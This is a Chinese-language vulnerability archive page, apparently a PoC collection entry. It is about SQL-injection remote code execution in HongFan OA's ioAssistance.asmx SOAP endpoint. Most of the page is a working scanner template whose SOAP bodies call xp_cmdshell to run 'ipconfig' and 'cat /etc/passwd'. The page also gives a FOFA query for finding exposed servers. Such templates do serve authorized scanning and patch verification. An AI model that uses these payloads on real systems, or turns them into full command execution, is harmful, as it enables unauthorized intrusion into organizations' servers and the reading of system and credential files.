---
title: 'hongfan-oa-ioassistance-rce: 红帆OA ioAssistance.asmx 注入RCE'
cve: ''
severity: 高危
type: ''
vendor: 红帆
product: HongFan OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hongfan-oa-ioassistance-rce.yaml
biupoc_url: https://poc.biu.life/ti/DapPMmMd4QDXLmMovm4BR5Uq3D4qYj2jy7q0lwBVfTiYiprkmLNPIvwXXVgz_1aViYu1c-tqt6E92hnBRnQ8a7yyCXdP6-7axyh8i-4lLyHXsuM
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hongfan-ioffice-rce.yaml
- https://github.com/D2550/ioffice_exp
- https://github.com/xinyisleep/pocscan
- https://s4e.io/tools/hongfan-oa-ioassistance-asmx-remote-code-execution
- https://cn-sec.com/archives/2545206.html
- https://github.com/projectdiscovery/nuclei-templates/issues/7986
- https://cn-sec.com/archives/2267009.html
---

# hongfan-oa-ioassistance-rce: 红帆OA ioAssistance.asmx 注入RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DapPMmMd4QDXLmMovm4BR5Uq3D4qYj2jy7q0lwBVfTiYiprkmLNPIvwXXVgz_1aViYu1c-tqt6E92hnBRnQ8a7yyCXdP6-7axyh8i-4lLyHXsuM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：HongFan OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="红帆-ioffice"

## PoC

```yaml
id: hongfan-oa-ioassistance-rce

info:
  name: 红帆OA ioAssistance.asmx 注入RCE
  author: duan
  severity: high
  verified: true
  description: |-
    fofa: app="红帆-ioffice"
  reference:
    - https://github.com/FridaZhbk/pocscan/blob/ee0c74e68ec95b82a4e4ebcdb961d6ed18a44b77/%E7%BA%A2%E5%B8%86/oa%E7%BA%A2%E5%B8%86ioAssistance.asmx%E6%B3%A8%E5%85%A5RCE.py#L47
  tags: hongfan,oa,rce
  created: 2023/06/25

rules:
  r0:
    request:
      method: POST
      path: /ioffice/prg/set/wss/ioAssistance.asmx
      headers:
        Content-Type: text/xml; charset=utf-8
        Soapaction: "http://tempuri.org/GetLoginedEmpNoReadedInf"
      body: |
        <?xml version="1.0" encoding="utf-8"?>
        <soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
        <soap:Body>
        <GetLoginedEmpNoReadedInf xmlns="http://tempuri.org/">
        <sql>exec master.dbo.xp_cmdshell 'cmd /c ipconfig'</sql>
        </GetLoginedEmpNoReadedInf>
        </soap:Body>
        </soap:Envelope>
    expression: response.status == 200  && response.body.bcontains(b'Windows IP')
  r1:
    request:
      method: POST
      path: /ioffice/prg/set/wss/ioAssistance.asmx
      headers:
        Content-Type: text/xml; charset=utf-8
        Soapaction: "http://tempuri.org/GetLoginedEmpNoReadedInf"
      body: |
        <?xml version="1.0" encoding="utf-8"?>
        <soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
        <soap:Body>
        <GetLoginedEmpNoReadedInf xmlns="http://tempuri.org/">
        <sql>exec master.dbo.xp_cmdshell '/bin/bash -c "cat /etc/passwd"'</sql>
        </GetLoginedEmpNoReadedInf>
        </soap:Body>
        </soap:Envelope>
    expression: response.status == 200  && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_hongfan-oa-ioassistance-rce-红帆oa-ioassistance-asmx-注入rce.yaml`](../../pocs/2025/2025_hongfan-oa-ioassistance-rce-红帆oa-ioassistance-asmx-注入rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hongfan-oa-ioassistance-rce.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hongfan-ioffice-rce.yaml
- https://github.com/D2550/ioffice_exp
- https://github.com/xinyisleep/pocscan
- https://s4e.io/tools/hongfan-oa-ioassistance-asmx-remote-code-execution
- https://cn-sec.com/archives/2545206.html
- https://github.com/projectdiscovery/nuclei-templates/issues/7986
- https://cn-sec.com/archives/2267009.html
